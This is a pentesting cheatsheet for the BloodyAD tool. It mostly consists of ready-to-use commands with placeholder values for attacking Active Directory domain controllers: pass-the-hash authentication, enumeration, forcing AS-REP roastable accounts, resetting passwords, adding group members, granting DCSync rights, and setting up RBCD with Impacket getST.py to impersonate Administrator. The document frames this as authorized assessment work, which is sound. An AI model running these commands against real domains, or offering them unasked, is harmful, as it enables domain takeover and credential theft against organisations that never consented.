# BloodyAD

Back to [Cheatsheets](README.md) · Related: [Windows and Active Directory](windows-ad.md)

[BloodyAD](https://github.com/CravateRouge/bloodyAD) performs targeted LDAP and SAMR operations against a domain controller. It is useful for reading directory attributes and for abusing delegated permissions during an authorized Active Directory assessment.

> Reference: [BloodyAD notes — GenericWrite example](https://notes.incendium.rocks/pentesting-notes/windows-pentesting/tools/bloodyad#genericwrite-example)

## Authentication

Password authentication:

```bash
bloodyAD -u '<USERNAME>' -d '<DOMAIN>' -p '<PASSWORD>' --host <DC_IP> <ACTION>
```

NT hash authentication:

```bash
bloodyAD -u '<USERNAME>' -d '<DOMAIN>' -p ':<NT_HASH>' --host <DC_IP> <ACTION>
```

## Enumeration

```bash
# Group members
bloodyAD -u '<USERNAME>' -d '<DOMAIN>' -p '<PASSWORD>' --host <DC_IP> \
  get object '<GROUP>' --attr member

# Domain password policy
bloodyAD -u '<USERNAME>' -d '<DOMAIN>' -p '<PASSWORD>' --host <DC_IP> \
  get object 'DC=<DOMAIN>,DC=<TLD>' --attr minPwdLength

# All domain users
bloodyAD -u '<USERNAME>' -d '<DOMAIN>' -p '<PASSWORD>' --host <DC_IP> \
  get children 'DC=<DOMAIN>,DC=<TLD>' --type user

# UserAccountControl flags
bloodyAD -u '<USERNAME>' -d '<DOMAIN>' -p '<PASSWORD>' --host <DC_IP> \
  get object '<TARGET_USER>' --attr userAccountControl

# DNS records
bloodyAD -u '<USERNAME>' -d '<DOMAIN>' -p '<PASSWORD>' --host <DC_IP> \
  get dnsDump
```

## Common Write Operations

```bash
# Enable AS-REP roasting for an account
bloodyAD -u '<USERNAME>' -d '<DOMAIN>' -p '<PASSWORD>' --host <DC_IP> \
  add uac '<TARGET_USER>' DONT_REQ_PREAUTH

# Set a user's password
bloodyAD -u '<USERNAME>' -d '<DOMAIN>' -p '<PASSWORD>' --host <DC_IP> \
  set password '<TARGET_USER>' '<NEW_PASSWORD>'

# Add a user to a group
bloodyAD -u '<USERNAME>' -d '<DOMAIN>' -p '<PASSWORD>' --host <DC_IP> \
  add groupMember '<GROUP>' '<TARGET_USER>'

# Grant DCSync rights
bloodyAD -u '<USERNAME>' -d '<DOMAIN>' -p '<PASSWORD>' --host <DC_IP> \
  add dcsync '<TARGET_USER>'
```

## GenericWrite to RBCD

If a controlled user has `GenericWrite` over a computer account, BloodyAD can add Resource-Based Constrained Delegation (RBCD):

```bash
bloodyAD -d '<DOMAIN>' --host <DC_IP> \
  -u '<CONTROLLED_USER>' -p '<PASSWORD>' \
  add rbcd '<TARGET_COMPUTER>$' '<CONTROLLED_USER>'
```

```text
[+] <CONTROLLED_USER> can now impersonate users on <TARGET_COMPUTER>$ via S4U2Proxy
```

The delegation is only the setup step. Impersonation still requires an S4U2Proxy request, typically performed with Impacket's `getST.py`:

```bash
getST.py -spn cifs/<TARGET_HOST> -impersonate Administrator \
  -dc-ip <DC_IP> '<DOMAIN>/<CONTROLLED_USER>:<PASSWORD>'
```

Use the resulting ticket only within the authorized scope, and remove the delegation change during cleanup when the engagement allows it.

## Notes

* Confirm the exact source object and target object before modifying directory permissions.
* `GenericWrite` over a computer account can enable RBCD; `GenericWrite` over a user can allow attribute changes such as SPN or UAC updates.
* Prefer the least invasive operation that proves impact.
* Record the before-and-after state of every directory change.
* Do not publish credentials, hashes, or real domain data in these notes.
